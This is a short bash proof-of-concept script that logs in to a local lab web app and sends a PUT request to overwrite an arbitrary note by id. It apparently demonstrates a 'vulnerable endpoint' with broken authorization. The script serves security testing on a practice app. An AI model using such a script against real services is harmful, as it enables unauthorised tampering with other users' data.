#!/usr/bin/env bash

set -euo pipefail

if [[ $# -ne 4 ]]; then
    echo "Usage: $0 <username> <password> <note-id> <replacement-text>" >&2
    echo "Example: $0 swiftsoup-lab 'SwiftSoupLab123!' 1 'Changed through the vulnerable endpoint'" >&2
    exit 64
fi

base_url="${BASE_URL:-http://127.0.0.1:8000}"
username="$1"
password="$2"
note_id="$3"
replacement_text="$4"

login_payload=$(jq -n \
    --arg username "$username" \
    --arg password "$password" \
    '{username: $username, password: $password}')

login_response=$(curl --fail-with-body --silent --show-error \
    --request POST "$base_url/login" \
    --header 'Content-Type: application/json' \
    --data "$login_payload")

access_token=$(printf '%s' "$login_response" | jq --exit-status --raw-output '.access_token')

update_payload=$(jq -n \
    --arg value "$replacement_text" \
    '{value: $value}')

request_url="$base_url/notes/$note_id"

printf '\nREQUEST\n'
printf 'PUT %s\n' "$request_url"
printf 'Authorization: Bearer <REDACTED>\n'
printf 'Content-Type: application/json\n'
printf '%s\n' "$update_payload" | jq .

response_with_status=$(curl --silent --show-error \
    --request PUT "$request_url" \
    --header "Authorization: Bearer $access_token" \
    --header 'Content-Type: application/json' \
    --data "$update_payload" \
    --write-out $'\n%{http_code}')

response_status="${response_with_status##*$'\n'}"
response_body="${response_with_status%$'\n'*}"

printf '\nRESPONSE\n'
printf 'HTTP %s\n' "$response_status"

if printf '%s' "$response_body" | jq --exit-status . >/dev/null 2>&1; then
    printf '%s\n' "$response_body" | jq .
else
    printf '%s\n' "$response_body"
fi

if [[ ! "$response_status" =~ ^2[0-9][0-9]$ ]]; then
    exit 22
fi
